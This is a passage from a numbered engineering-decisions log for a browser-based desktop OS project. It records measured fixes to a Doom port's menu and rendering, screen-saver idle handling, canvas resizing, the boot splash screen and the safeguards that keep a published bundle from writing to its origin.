    nor any reference to `ICON_ART`. The agreement was kept by hand for exactly as long as the
    comment denied it — 400's shape, one file over.
    **THE TWO GATES ARE KEYED DIFFERENTLY AND THAT IS WHY NEITHER COVERS THIS.** `--check` iterates
    `sorted(DRAWINGS)`, which is leaf NAMES, so moving `WICON_SEARCH` from 11 to 14 changes no
    artwork, no byte and no row of that gate's output. `src/wm/icons.mjs`' `selfTest` iterates
    `0..WICON_LIMIT` and catches the missing DRAWING. Nothing caught the missing `ICON_ART` ROW:
    `iconArtPath(id)` answers `null` for an id the table was not moved to, and a desktop row falls
    back to its path's icon with nothing raised anywhere — a correct-looking picture of the wrong
    thing, which is this repository's most expensive failure mode.
    `art_coverage` in `scripts/mkicons.py --check` is the gate, and it fires four ways: an
    `ICON_ART` name the ABI does not define, a name outside `0..WICON_LIMIT`, a row whose leaf has
    no drawing, and a drawing no row names. Each was proven against the real files, each caught by
    its own clause.
    **AND THE ONE EXEMPTION NAMES ITS OWNER RATHER THAN BEING A SKIP.** `doom` has no drawing here
    because `scripts/mkdoomicon.mjs` reads `M_DOOM` out of the WAD — id Software's logo is not
    redistributable, so the wordmark is Freedoom's own bytes and not a transcription, and that needs
    a WAD directory this file cannot open. `ELSEWHERE` asserts the named script still EXISTS, so an
    exemption cannot outlive its owner; that is the fourth clause above and it fires.
    **The collision this was found next to is worth the address.** Three branches each claim icon
    id 11 — `origin/main` and the Doom work as `WICON_DOOM`, a sibling session's as `WICON_SEARCH`,
    with `WICON_LIMIT: 11` on both — while this branch is dense over 0..13. Whichever moves,
    `WICON_LIMIT` is the MAX ID and not a count, asserted three ways in `src/abi.mjs`' `selfTest`
    (`Math.max(...icons) !== WICON_LIMIT`, `icons.length !== WICON_LIMIT + 1`, and no duplicates),
    so a renumber that sets the limit to the row count fails at module load.

453. **A canvas sized `width: 100%` is a LIVE BINDING to a box that moves before its backing store
    does, so every frame of a resize drag RESAMPLES a 1:1 surface — and three instruments reported
    that nothing moved.** `src/wm/surface.mjs` styles every surface canvas `width: 100%;
    height: 100%`, which is load-bearing for the kernel's area accounting (D31) and the governor's
    ring (49). During a resize the body's box changes the instant the drag handler writes the
    frame's size, while the store only changes when the kernel grants a new surface and the process
    repaints — one frame later. For a surface meant to be 1:1 the browser spends that frame scaling
    the old pixels into the new box, so the whole picture moves by (box / store).
    **Measured** at dpr 2 on a 5 CSS px per frame drag of the control panel's south-east grip, with
    an in-page `requestAnimationFrame` recorder: **40 of 136 animation frames scaled, worst 2.10%,
    in ALTERNATING SINGLE FRAMES** — a ~30 Hz pulse through every glyph on the window, which is
    what a reader reported as text undulating. It is every resizable 1:1 surfaced program and not
    one: `files`, `editor`, `top`, `strace`, `wchan`, `debugfs`, and `inspect` and `syscount` on a
    sibling branch.
    **THE RULE IS MEASURED AND NOT DECLARED.** `win-surface` carries a width and a height and has no
    field for intent, so the constructor compares the grant to the box AFTER the append: equal means
    1:1 and the CSS box is pinned to the backing store; smaller means the stretch IS the picture and
    the fill stays. `src/bin/doom.mjs` asks for 320x200 inside a 960x600 window and
    `src/bin/img.mjs` for a fixed first surface, so a rule that pinned everything would draw
    both small in a corner. The tolerance is one device pixel per axis, because a client box is
    fractional and a program asks in whole device pixels.
    **The accounting claim is strengthened, not weakened**: a pinned box equals its container's at
    the grant, so the settled rendering is identical to the fill's, and what changes is the
    TRANSIENT — where the accounted area and the rendered rectangle used to disagree.
    **THE INSTRUMENT IS THE MORE USEFUL HALF.** Three successive harnesses printed `0.0%` and could
    not have printed anything else. A per-sample `page.evaluate` is a 15-18 ms CDP round trip on
    this machine, so a Python polling loop takes ONE SAMPLE PER FRAME and cannot resolve a
    one-frame artefact; the first two also slept 250-300 ms after each pointer move and so sampled
    only the settled state. This is `CLAUDE.md`'s lever species one level out — not a lever that
    cannot move, but an instrument whose sampling rate is below the frequency of its subject, which
    reports a clean zero in both worlds. What resolved it was moving the sampler INSIDE the page,
    onto `requestAnimationFrame`, and reading the log out once at the end.
    **And the obvious clause is tautological after the fix.** "The store equals the box times the
    dpr" samples the canvas's own box against its own store, and the fix sets the first from the
    second. `bench/surface-pin/probe.py` therefore asserts the three readings that are not: the
    settled canvas still FILLS the body (a pin is a snapshot where the fill was a binding, so a
    permanent gap is how this change fails), a SCALING surface is still stretched, and the rule
    SEPARATES two surfaces in ONE document at ONE dpr — `files` at `1264px` / `flex: 0 0 auto`
    beside `doom` at `100%` / `1 1 auto`. A rule that pinned everything or nothing satisfies the
    first two and fails the third. `--control no-pin` is the tree as it shipped and moves exactly
    those three.
454. **A program whose only interface is its manual page has controls a reader cannot check, and a
    pause menu for it MUST pause — which vanilla Doom's does not — because the page that reads the
    keys is the page that takes them.** `src/bin/doom.mjs` carried every binding in
    `src/doc/doom.txt` and nowhere a running process could show one, which is how "the controls are
    not Doom's" (393) became a report nobody could have settled from the screen. §17 is
    `m_menu.c`: a main page, the skill page New Game is, Options, and a controls page that prints
    the table and takes a key press into it.
    **THE PAUSE IS THE PART THAT IS NOT TRANSCRIBED, AND THE REASON IS MEASURED.**
    `M_StartControlPanel` sets `menuactive` and `G_Ticker` goes on running `P_Ticker` under it — in
    1993 the monsters kept coming while the menu was up and only `key_pause` stopped them. A rebind
    prompt SWALLOWS THE NEXT KEY, so a reader reading the controls has given up the controls, and a
    monster reaching them leaves them dead with no key that answers. So `paused` is transcribed from
    `G_Ticker` and opening the menu sets it, which is also what every port from Doom 95 on does. A
    paused frame is still DRAWN: `pausedFrames` rises while `tics` does not, and a port that merely
    stopped rendering reads identically on frames, pixels and syscalls.
    **AND OPENING IT MUST RELEASE EVERY HELD KEY, which is the defect the pause HIDES.** §14 holds a
    direction while `down` is set and clears `down` only on a release that reaches `releaseHold`;
    the menu swallows keys, the release of whatever was held included. A surviving hold thrusts
    nothing while the world is not ticking, so every figure taken over the paused frames is
    identical in both worlds — the symptom appears only on the far side of the close, as a player
    who walks with no key down, and in a restart that leaves them walking away from the map's own
    start. `bench/m37-doom/menu.mjs --control holds-survive-the-menu` reads it as `heldThrusts` and
    `backAtStart`, and the first declaration of that control named a figure that cannot move.
    **A REBIND IS A REPLACE AND A STEAL, AND ONLY THE SECOND NEEDS PROVING.** `KEYMAP` held
    characters with the four arrows in a second object beside it, so `forward` could be bound to `w`
    and never to Up; the table is now keyed by a TOKEN — a lower-cased character, `SPACE`/`TAB`, or
    an arrow's name — which is one namespace a menu can write into and a config file can spell.
    Binding a key another action holds TAKES IT, because two rows claiming one key make `actionFor`
    answer whichever `Object.entries` reaches first: a binding the page shows and the reader cannot
    use. `wIsNothing` does not separate those worlds — a replace stops `w` naming anything either
    way — so the reading is `actionFor` on the contested key.
    **AND THE SHIPPED WAD CARRIED NO MENU ARTWORK AT ALL.** `scripts/trimwad.mjs` sweeps `ST*` by
    prefix and nothing else outside the marker runs, so all 82 `M_*` lumps were dropped and
    `blitPatch` answers zero for an absent patch — a menu drawn from them would have been a blank
    rectangle with nothing raised. Seven are now carried BY NAME and the assembly refuses if one is
    missing. By name and not by prefix, which is the opposite of the `ST*` rule and for its reason:
    `st_stuff.c` builds its names with `sprintf` so a list there would copy a generated set, while
    `m_menu.c`'s are a literal table, and a blanket `M_` prefix also carries Freedoom's fifty-odd
    Boom and Crispy rows for menus no code here can reach. The seven are the four things with no
    text form — the title, the cursor's two blink frames, and the slider's three caps and its dot.
    Every WORD goes through `hu_font`
    (`STCFN033`–`STCFN095`, which the `ST*` sweep already carried) because `SETUP.EXE` held the key
    bindings and shipped no artwork for them, so a patch-per-item page beside a text page would be
    two interfaces in one program.
    **AND A PAGE EVERY CLAUSE PASSED COULD NOT BE READ.** `drawMenu` returned 8,261 pixels, every
    glyph was in the right place, and a screenshot is what found it: `m_menu.c` draws straight over
    the live view because its items are 15-pixel outlined patches, and 7-pixel `hu_font` over a lit
    wall is not that. **Measured** on E1M1's opening room — the font's body at relative luminance
    0.1835 against a 99th-percentile background of 0.1450, a separation of 1.27 — where separation
    is the PLAIN ratio of the two, a word this names because the first draft quoted 1.20, which is
    WCAG's padded `(hi + 0.05) / (lo + 0.05)` and a different formula from the one the probe
    asserts. Two numbers for one reading is how a figure stops being reproducible. The view is
    dimmed
    through a row of `COLORMAP`, which adds no mechanism and invents no colour (every lit pixel in
    the frame already came out of one, and `R_DrawFuzzColumn` dims the spectre the same way), at
    `LIGHT_LEVELS / 2` — the midpoint of the only brightness scale there is, and derived rather than
    chosen. Same background, 0.0344: a separation of 5.34.
    **THE FLOOR IS A SEPARATION AND NOT WCAG'S 4.5:1, AND SAYING SO IS THE POINT.**
    `mockups/theme.html`
    holds this system's own chrome to 4.5 and it is UNREACHABLE here: on the padded formula the ink
    clears 4.5 only against a background below 0.0019, and even an all-but-black row 28 reads
    0.0054.
    The font's colour is not this program's to change — a borrowed floor would have been met by
    blacking the view out entirely, which is not a menu over a paused game.
    **The control reads a LUMINANCE and not a count**, because `drawMenu` returns the same pixel
    count in both worlds — `--control no-dim-behind-the-page` moves the separation from 5.34 to
    1.27 and holds every pixel count, which is exactly the shape of the defect.
    **A MENU IS THREE STATES AND THE SECOND ONE IS A TRAP.** `active` and `paused` are set together
    and only `menuResponder`'s own `closed` clears the second, so a page that shuts WITHOUT
    reporting it leaves the world stopped and the menu gone: Backspace on the main page did exactly
    that, and the only ways out were the quit key and guessing Escape twice. A clause on `m.active`
    cannot see it — the reading is the flag the LOOP acts on.
    **AND A MESSAGE IS THREE FIELDS OF ONE FACT.** `said`, `saidAt` and the forced flag were written
    by six call sites that each set two of them, so `Messages OFF` — which forces its own notice —
    left the flag set and the next pickup printed as well, the setting suppressing nothing until
    something happened to clear it. `messageUp` is the one expression now, extracted for
    `handleKey`'s
    reason: the defect was a COMPOSITION living inside the loop where no clause could reach it.
    **A STEAL IS ONLY HONEST BETWEEN ROWS A READER CAN PUT BACK.** `bindTo` takes a token off every
    other action, and three kinds of row are not a reader's to lose: `map` and `quit`, which the
    page itself prints as FIXED, and `1`–`7`, which `actionFor` tests BEFORE it walks the table.
    Binding Tab to a direction emptied the automap row, `x` removed the only key that ends the
    program, and `1` printed `USE 1` while the fist stayed selected — each silently, each the
    "binding a reader can see and cannot use" the steal exists to prevent. `bindRefusal` is the one
    rule and it runs in the menu AND over the config file, because a hand-edited row asks for the
    same thing.
    **AND NONE OF THAT SAYS THE KEY ARRIVES.** `bench/m37-doom/menu.mjs` builds its own event
    records, so it proves what the program does WITH a key and nothing about whether one reaches it
    — and Escape is the one key here with no `WKEY_*` row at all: bytes 27, 10 and 127 come only
    out of `src/wm/terminal.mjs`'s `bytesForKey`, which `src/wm/winhost.mjs` consults BEFORE
    `keysymForKey`. A feature keyed to the one spelling the ABI does not carry needs the real path.
    `bench/m37-doom/menu-desktop.py` drives it: a real boot, `doom` typed at the real prompt with
    `Input.dispatchKeyEvent`, then Escape, and the reading is the SURFACE — mean luma over the rows
    `dimView` writes, band by band. **Measured**: 36.22 → 27.43, 20 of 24 bands darker, against
    0.00 and 0 of 24 for `--prove-failure`'s non-Escape key. Three defects in the gate itself before
    it could say anything, each of which made it green or red over the wrong pixels: `wins[0]` is
    the DESKTOP and not the terminal on a real boot (three windows), `.window canvas.surface`
    matches the desktop shell's own 2560x1720 surface before Doom's 320x200 one, and a sample over
    the whole canvas includes four bands of `STBAR` — which is deliberately not dimmed, so it read
    17 of 24 and looked like a partial dim.

455. **A control the interface prints and refuses to change owes a reason that is about THIS
    program, and three of the four did not have one — while the fourth was bound to nothing at
    all.** 454's controls page printed six rows as fixed. A reader asked why, and the answers did
    not survive: the weapon digits were fixed only because `actionFor` tested a `WEAPON_KEYS` list
    BEFORE it walked the bind table, which is a defect and not a constraint; `quit` was fixed
    because vanilla quits on `F10` through `M_Responder`, which says nothing about a port whose
    quit is a byte key; and the mouse was not a key at all, so printing it among the bindings was a
    category error — `m_misc.c` has `use_mouse` and a reader asked for exactly that, a toggle whose
    OFF drops every pointer sample INCLUDING the button, because a reader who switches the mouse
    off has usually switched it off for the firing.
    **AND `map` WAS BOUND TO NOTHING, WHICH IS 393 REPEATED BY THE PAGE BUILT TO PREVENT IT.** It
    carried `TAB` for the whole of M37; `applyAction` has no `map` case, so the press fell through
    every branch and was swallowed, while `src/doc/doom.txt` and the controls page both advertised
    an automap. Nothing raised, nothing measured it, and the reader found it by asking what the row
    was for. The row is deleted rather than left looking live, and `am_map.c` is named as owed.
    **THE ONE REAL CONSTRAINT IS THE ABI'S AND IT PRODUCES TWO SPELLINGS, NOT A REFUSAL.** A bare
    modifier press reaches a process as nothing — the keysym table has no row for one — so no
    prompt can read Shift going down. That does not make `run` unbindable; it makes it bindable two
    ways. A modifier binding is read off the `mods` word of the event it modifies (exact, no
    release needed) and is reached by the left and right arrows CYCLING the four; an ordinary-key
    binding is tracked by `holds` like the trigger and is reached by Enter. `isModToken` is the one
    test and `modifierOn` the one reader, so a caller cannot sample the wrong half. What is refused
    is only the mismatch, in each direction, because neither could WORK — and refused by name, in
    the menu and over the config file alike.
    **RUN IS SAMPLED EVERY TIC AND NOT AT THE PRESS**, which a modifier cannot be: `h.run` is what
    the `mods` word said when the DIRECTION was pressed, so a reader who starts walking and then
    holds a rebound run key never speeds up. `G_BuildTiccmd` reads `gamekeydown[key_speed]` every
    tic and this now ORs the live hold with the recorded flag.
    **Strafe keeps the seam and it is stated rather than hidden**: run scales a step, where strafe
    changes WHICH action is held, and `heldNow` returns rows by name — so a turn key already down
    when strafe goes down keeps turning until it is released. `P_MovePlayer` rebuilds the whole
    command each tic and has no such seam.
    **The round trip is what caught the format lying.** `validToken` did not carry the modifier
    tokens the writer puts in `key_speed`, so every run reported a config it could not read and
    both rows fell back to their defaults — found by a clause comparing `formatConfigText` against
    `parseConfigText` rather than either against a literal, which is the only reading that can see
    an inverse that is not one.
    **And `heldNow` threw for every caller that rolled its own `holds`.** `modifierOn` asks it about
    `run`, which an object assembled from `HELD_ACTIONS` alone has no row for, so reading `h.at` off
    `undefined` took `bench/m37-doom/specials.mjs` down. A row the caller did not build is NOT HELD;
    `actions` and `holds` are both the caller's and are allowed to disagree.



456. **THE IDLE CLOCK IS RESET BY AN INPUT RECORD AND NEVER BY A SYSCALL, OR THE SCREEN SAVER
    RESETS THE CLOCK IT IS WAITING ON.**
    A screen saver repaints while it is up, and every repaint is a `win_draw`. An idle clock fed by
    syscall activity is therefore moved by the saver's own drawing, so the saver that just blanked
    sees the idle time fall below its timeout and comes straight back down — and nothing throws,
    `/proc/idle` reads correctly the whole time, and the only symptom is a screen that never stays
    blank.
    **Measured** 2026-12-16, `bench/m38-screensaver/probe.mjs --control idle-from-any-syscall`,
    plain node v18.20.2 on macOS 26.7.3 / Apple M2 Pro: a blanked saver survives **0 of 1,000
    frames** in that world and 1,000 of 1,000 in this one. The control patches the shipped
    `src/kernel/wins.mjs` so `WinMgr.draw` calls `noteInput`, which is where "any syscall" actually
    bites.
    The reset therefore lives in `WinMgr.feed` and nowhere else — the one place an input event
    enters the kernel, which is the same reason `WinMgr.pointer` lives there. X11 puts the count in
    the same place for the same reason: the server sees every event, which is why MIT-SCREEN-SAVER's
    `idle` is the server's number and not a client's
    (<https://www.x.org/releases/X11R7.7/doc/scrnsaverproto/saver.html>).
    **The first version of that control was INERT and the gate caught it**, which is the half worth
    recording: it renamed `noteInput` and defined an identical one beside it, so it patched a real
    file, matched its needle exactly once, and changed nothing. Two declared clauses held and the
    run exited 4. `CLAUDE.md`'s lever species, arriving in the control of a change written against
    that very paragraph.

457. **A BUTTONLESS POINTER MOVE TO THE POINT THE POINTER ALREADY OCCUPIES IS NOT A READER DOING
    ANYTHING, AND COUNTING ONE MAKES THE SCREEN SAVER DISMISS ITSELF.**
    An element appearing under a stationary cursor makes a browser report that cursor again, and a
    full-screen window appearing under a stationary cursor is precisely what a screen saver blanking
    IS. So the arrival of the saver produces a move record at the position the pointer has not left,
    the idle clock resets, the saver comes down, the timeout expires again, and the desktop cycles
    for ever with nobody in the room.
    The test is `WinMgr.#readerMoved` and it is exact equality rather than a slop radius, because
    these coordinates are the page's own integers for one physical sample and not a reading off a
    shaky device. xscreensaver spells the same idea as `pointerHysteresis` and does use pixels,
    because X11's number comes from hardware.
    **`WinMgr.pointerAt` is kept apart from `WinMgr.pointer` and the split is required.** That record
    is about a GESTURE and is cleared to `{win: 0, down: false}` whenever a modal suppresses an event
    (constraint 244); this one is about a PLACE and must survive exactly that, because the pointer
    did not teleport because a dialog opened. One record would have to be cleared and not cleared at
    the same moment.
    A press, a release, a wheel notch and a key always count, whatever the position: a reader can
    click twice without moving, and that is two things they did.
    **Measured** 2026-12-16, `bench/m38-screensaver/probe.mjs --control idle-on-a-still-pointer`,
    plain node v18.20.2 on macOS 26.7.3 / Apple M2 Pro: one still move per frame for 1,200 frames
    dismisses a saver **1,200 times** in that world and **0** in this one.
    **What is NOT claimed here is the browser behaviour.** No measurement in this repository
    establishes that any particular engine emits that record on that layout change; the guard is
    justified on its own terms — a move that did not move is not a movement — and the measurement
    above is of the MECHANISM over a synthetic stream. A claim about the engines would need
    `scripts/cdp.py` and `scripts/bidi.py` and is recorded as owed in `MILESTONES.md` M38.

458. **A SCREEN SAVER'S GEOMETRY IS THE WHOLE SURFACE AND NOT THE WORK AREA, AND NOTHING MAY BE
    RAISED OVER IT.**
    `Win.workArea` is the desktop MINUS the strip the shell reserved (`WinHost.reserve`), so a saver
    sized to it stops exactly at the top of the taskbar: the bar stays on screen, lit, under a screen
    that is otherwise blank. That single word is the whole difference between `WROLE_SCREENSAVER` and
    `WST_MAX`, and it is why a saver is a ROLE and not a show state — `WST_MAX` means "as big as a
    window may be" and a saver is not a window in that sense.
    **Measured** 2026-12-16, `bench/m38-screensaver/probe.mjs --control saver-sized-to-the-work-area`,
    plain node v18.20.2 on macOS 26.7.3 / Apple M2 Pro: over a 1280x820 surface with a 40 px strip,
    `Win.boxForState` answers 820 px high here and 780 px in that world. The clause is called on
    `Win.prototype` over a hand-built receiver because the constructor needs a DOM, and
    `Win.prototype.workArea` is on the receiver too rather than stubbed — a stub would measure an
    expression one call shallower than the one that ships.
    **The raise pin is the second half and it is reachable without a reader.** A click is input and
    input takes the saver down, so a window cannot be raised over it by hand — but `win_raise` is a
    syscall, so a program on a timer raises one with nobody at the keyboard, and `win_create` does
    the same. `WinMgr.#pinScreensaver` puts the saver back at the end of the stack before the order
    is posted, from both call sites, and `stats.pinnedSaver` is the reading.
    **The raise is GRANTED and not refused**, which is the asymmetry with the desktop's own clause:
    the window really is above every other window, it is simply not above the saver. A refusal would
    also leave it where it was once the saver came down, which is not what it asked for.
    **A clause about the pin must not be written as a position.** `--control no-raise-pin` was first
    read as wider than its declaration because a second clause — "the raise was granted" — had been
    written as "second from the top of the stack", which is the pin measured again under another
    name. Granted is read off `stats.raises` and `stats.blocked`.

459. **THE BOOT'S BLANK GAP IS COVERED, AND THE COVER IS NEVER ON THE REFUSAL PATH.**
    Between `diag.open = false` and the desktop arriving, `www/index.html` shows nothing: the
    preflight has collapsed itself and `body.live` is not on yet, while the kernel boots, `/usr`
    mounts about 9 MB over the provider interface and `stageDesktop` opens windows one at a time. A
    reader meets a dark rectangle for that whole time, which is the same picture as a boot that
    failed — constraint 283's rule paying out a second way.
    The COVER is raised AFTER `requireIsolation` has returned true and taken down after
    `stageDesktop` returns, and that position is the whole of its correctness: everything above it
    can still refuse into the panel, and a cover over a refusal is a cover over the only thing a
    reader has. It is also taken down by the `catch`, before the panel is reopened, and by
    `alertReader` — a mixed deploy is reported mid-boot and its one instruction is "reload", which
    must not be behind a full-screen cover.
    **THERE ARE TWO SCREENS AND THEY ARE DELIBERATELY NOT ONE.** The preflight is a CONSOLE — the
    capability rows as a kernel's own log, bracketed monotonic stamps down the top left, signed off
    with `Loading, please wait…` — and `#splash` is the graphical start-up screen that covers the gap
    after it. That is the order a machine boots in, and it is also the order this constraint wants:
    text while there is text to say, a picture over a wait that has nothing to say at all.
    It was briefly ONE element over both, shown from the module's first statements and made opaque at
    `splashOn`. That shape works and the owner's answer is still the division — so the record of it
    is here rather than in a silence: the cost of one element is that every claim the screen makes
    has to be separated from its identity by hand (`data-boot`, a `hidden` gate, a bar armed by
    script), and the cost of two is a picture that has to be fetched before it is shown. The second
    is one `<img>` inside a `hidden` block.
    **THE ARTWORK IS THE OWNER'S OWN AND NEVER MICROSOFT'S.** The layout is XP's and the mark in the
    middle of the real one is the four-pane flag, which is a trademark — the same refusal
    `src/wm/aero.mjs` records for the start orb. **The whole photographic frame and not a crop of
    it**, by instruction; 512x384, which is also how a check tells the frame from the square crop
    that preceded it.
    **`hidden` IS IN THE MARKUP**, so a page whose module fails to parse shows the console and no
    screen at all. A screen that defaulted to visible would be shown by exactly the load where the
    console is the only channel there is.
    **AND A REFUSAL NEEDS NOTHING UNDONE, WHICH IS WHAT THE DIVISION BUYS.** `splashOn` sits below
    every exit that can refuse — the table's own `fatal`, `requireIsolation` returning false, and the
    `catch` around `live()` — so no picture was ever raised and the console is still the whole page.
    The one-element shape needed a `bootStopped` on each of those three exits, and the middle one is
    the one a critic found: `requireIsolation` RETURNS rather than throwing, so neither of the others
    covered it, and the refusal it wrote into the panel was read under a marching bar.
    **THE STAMP IS A READING AND IT RIDES THE CELL AS DATA.** `[    0.014161]` is `dmesg`'s field —
    `performance.now()`, six decimals, right-aligned in ten columns — written to `data-at` when the
    row is MEASURED and drawn by `content: attr(data-at)`. Two reasons it is not in the cell's text:
    `scripts/check.py`'s `READ_PREFLIGHT` matches `cells[0].textContent` against `PREFLIGHT_ROWS` by
    name, so a prefix there renames every row and the harness reports the page and its own
    expectations as disagreeing; and a stamp a reader cannot check is a decoration. The three rows
    measured inside the capability worker carry visibly later figures than the seven synchronous
    ones, and that gap is the probe's latency — the one thing on the screen a reader can time.
    **THE MARK'S CEILING IS A MEASUREMENT AND NOT A MARGIN.** `min(320px, 46vh)` is sized so that a
    short viewport shrinks the mark rather than pushing the bar and the phase line off the bottom:
    without the `vh` term the block overhangs by 27 px at 360x400, 36 px at 320x380 and 45 px at
    740x360, while every viewport from 390x640 up is clear — which is the general case, **the sizes
    that pass are the ones that say the least.**
    `bench/boot-screen/probe.py` reads the geometry back at eight viewports and carries that world
    as a control; `bench/boot-screen/firefox-boot-screen.py` reads the same two ends in the
    other engine, which is where a layout made of `min()` and `vh` can disagree, and finds the same
    figures.
    **THE CONSOLE IS TERMINAL ONLY ON A REFUSAL, WHICH IS WHERE IT IS READ.** A healthy load's module
    ends in a top-level `await live()`, so `Page.loadEventFired` does not fire until the desktop is up
    and `body.live` is on — and `body:not(.live)` is what draws the stamps. A clause reading the
    console "during" the preflight is racing the staging: measured, the `::before` comes back
    `"[  0.071660] "` before that class and `none` after it, and two control runs reported an
    undeclared red over a console that draws perfectly.
    **IT IS `position: fixed` AND NOT A FLEX ITEM**, unlike the diagnostics strip. `#desktop` is what
    the taskbar reserves out of and what every frame is clamped into, so a flex child here would take
    height from it for the length of the boot and `WinHost.relayout` would measure the reduced box.
    **The measurement is per load and is not written here.** `report.splash.ms` is how long the page
    really had nothing to show on the reader's own machine, and `report.splash.phases` is the order
    it went through — so a boot that hung is a splash stopped at a named phase rather than a timeout
    with no reason, which is `CLAUDE.md`'s harness-honesty rule applied to the product's own screen.
460. **A flat list of "Pin cat", "Pin editor", "Pin files" … is fourteen verbs about other rows, and
    the row they are about is the one a reader right-clicks.** The pin toggles were published flat
    into the start menu, one per pinnable program, and the reason recorded in `src/bin/desktop.mjs`
    was real: `win_menu` has no submenu, and nothing in this ABI lets a PROCESS raise a menu over a
    start-menu row — that row is the shell's DOM and a program never hears it was hovered (D39).
    **What that argument missed is that the process does not have to raise it.** The rows are
    already published and the page already holds them, so the page can draw them on a right-click
    without learning anything new. `WIT_OWNER` is the field that says which row an action belongs
    to: the toggle keeps `WITEM_MENU`, so its index still validates against the published list, and
    the owner moves only WHERE the shell draws it. The activation is the same `WITEM_MENU` index an
    inline row would have sent, so no second way to start a program was added and D39's seam did not
    move — the rows are still the process's and the drawing is still the page's.
    **The flag was NOT reused, and that is the load-bearing half.** `WEV_ITEM`'s `where` of
    `WITEM_CONTEXT` indexes the rows of an OPEN `win_menu` and not the published list — two lists in
    the kernel, which `src/wm/taskbar.mjs`'s `openContextMenu` says in as many words — so an owned
    row reporting `WITEM_CONTEXT` would be an index into the wrong one, which is a row that launches
    whatever happens to sit at that index.
    **`openRowActions` MUST NOT be merged with `openContextMenu`**: one draws `items` and answers
    `WITEM_MENU`, the other draws a menu's own rows and answers `WITEM_CONTEXT`, and one renderer
    over both needs a parameter telling the cases apart. The gesture has the four spellings every
    context gesture in this shell already has — the right button's PRESS (Windows 7's timing),
    `contextmenu` refused so that one gesture does not open two menus (279), Shift+F10 and the Menu
    key, and a long press (373).
    **It replaces the start menu rather than nesting inside it**, which is where this departs from
    Windows 7, and the reason is this shell's own: there is ONE popup element, reused by the jump
    list, the window list and the start menu, and a second would be a second dismissal path to keep
    in step.
    **Measured** by `www/m22.html`'s pin proof, which right-clicks the program row and asserts the
    popup it opened is `row-actions` and that the pin row's index is NOT the program row's — a
    clause that would pass over a shell drawing the owner instead of the action.

463. **A published bundle that could write to the origin that served it would let any visitor edit
    the live site, and `/usr` is writable on exactly that build.** Edit mode's write-through is
    refused by `cfg.ephemeral`, in `src/kernel/kernel.mjs`, and never by the absence of the
    endpoint.
    **The two polarities are opposite and they meet here.** A published bundle mounts `/usr`
    WRITABLE — that is 397's RAM tree, where a reader may break the system and get a pristine one
    back by reloading — while a developer tree mounts it read-only. Edit mode inverts that: it is
    the developer tree whose writes must land, in the working copy, through the origin that served
    the bytes. So the one combination that must never exist is `ephemeral + writeThrough`, and it is
    refused at the probe: `editCap` is `null` when `cfg.ephemeral` is true, so the capability is
    never even asked for.
    **The belt that does not depend on a check staying correct.** The endpoint lives in
    `scripts/serve.py`, a local development server, and `scripts/publish.py` ships no `scripts/` at
    all; `wrangler.toml` is an assets-only Worker with no `main`, so the deployed site runs no code
    that could accept a `PUT`, and `not_found_handling` stays `"none"` so no fallback answers 200
    where a capability document is expected. Any one of those suffices. The `cfg.ephemeral` refusal
    is the one that holds even if a future deploy breaks all three.
    **`probeEdit` refuses a body it cannot parse**, which is what stops a host answering 200 with a
    fallback page from reading as a capability — the case `src/kernel/providers.mjs`'s `local` row
    records as no longer detectable by the range probe.
    **Measured** by `bench/edit-mode/drive.py --control published-bundle`: the bundle is served with
    `--edit`, so the origin is offering, and the shell write is still accepted into RAM and read
    back by `cat` while the file on disk does not move. Against the deployed origin 2026-12-17,
    `GET /edit/` answered 404 with an empty body and `PUT` of a provider row answered 404.
    `noEditEndpointIsPublished` in `bench/m30-endpoint/probe.py` is the standing clause.
464. **An unpegged upper texture hangs by its FOOT, and anchoring it by its head draws a door's
    lintel from the wrong end of its own art.** `R_StoreWallRange` sets `rw_toptexturemid` to
    `worldtop` when `ML_DONTPEGTOP` is present and to `backsector->ceilingheight +
    textureheight[toptexture] - viewz` when it is not (`r_segs.c:598-607`), whose own comments read
    "top of texture at top" and "bottom of texture". `src/bin/doom.mjs` used the back ceiling in
    both cases, with no texture height added, so every unpegged upper in the game was drawn from
    row 0 down: a 128-row texture in a 32-row band showed its top 32 rows where vanilla shows its
    bottom 32. The lower texture was already right -- `ML_DONTPEGBOTTOM` picks between the front
    ceiling and the back floor and neither takes a height -- which is why only one of the two was
    wrong.
    **Nothing about the frame changes except which rows of the texture are in it.** The band is
    drawn, filled and counted either way, so `wallPixels`, `planePixels` and `unwrittenPixels` all
    hold; the one reading that moves besides the anchor's own is `distinctIndices`, and only because
    the wrong rows of the art happen to carry different palette entries.
    **The reading is a ONE-TERM check on the anchor and reads no pixel, and saying so is the
    point.** `upperFootOffBottom` is written through the drawn column's own `vStart` and `vStep` --
    what texel does this column reach at the row the back ceiling sits on, which must be the
    texture's height, one past its last row -- but substituting those terms, every other one
    cancels and the expression reduces to `pegTop - backSec.ceil`. It therefore moves for a wrong
    anchor, which is the defect, and cannot move for a wrong `vStep`, a wrong `backRow` or a sign
    error on `side.yOff`. The only thing coupling it to the picture is
    `--control upper-anchored-at-the-back-ceiling`; a reading of the painted texel is owed and is
    recorded as owed rather than claimed. `upperFootRows` is beside it because a zero would
    otherwise read as "no unpegged upper was drawn", and its floor is a tenth of the frame's
    columns rather than a round number.
    **Measured** 2026-12-17 on the reference machine by `node --experimental-loader
    ./bench/m20-verbs/loader.mjs bench/m37-doom/assets.mjs`: 96 of 320 columns of E1M1's first
    frame draw an unpegged upper, 0 of them anchored wrongly after and 96 of 96 before.
    `--control upper-anchored-at-the-back-ceiling` is that world, and it moves the anchor reading
    alone.
465. **Two perpendicular walls of one texture at one sector light meet as a single sheet with the
    corner invisible, and the cue that separates them is not lighting.** `R_StoreWallRange` does
    `lightnum--` for a seg whose two vertices share a `y` and `lightnum++` for one whose vertices
    share an `x`, before indexing `scalelight` (`r_segs.c:566-578`). There is no light source and
    nothing is computed: it is a flat offset by the direction a wall runs, and a diagonal gets
    neither. `src/bin/doom.mjs` had none of it for the whole of M37, and a reader looking at E1M1's
    store room reported its grey concrete as one surface.
    **It is a light LEVEL and not a colormap row**, which is why `wallLightRow` takes the offset
    rather than the caller adjusting `light`: the clamp belongs on the level, so a sector at 0
    cannot be darkened further and one at 255 cannot be raised, and a caller passing an adjusted
    `light` would have this function re-derive the level from it.
    **The SEG's vertices and not the linedef's**, and an exact comparison, which is what makes a
    diagonal fall through both arms.
    **Three readings, because one would not say it was transcribed.** Both arms must fire -- a sign
    test written the wrong way round adjusts half the walls backwards and still moves a single
    counter -- and their sum must be under the frame's wall columns, or the diagonal case has been
    lost. `--control no-fake-contrast` moves both and `distinctIndices` with them.
    **`midBandLit` is a poor instrument for it and that is worth recording.** The two arms move a
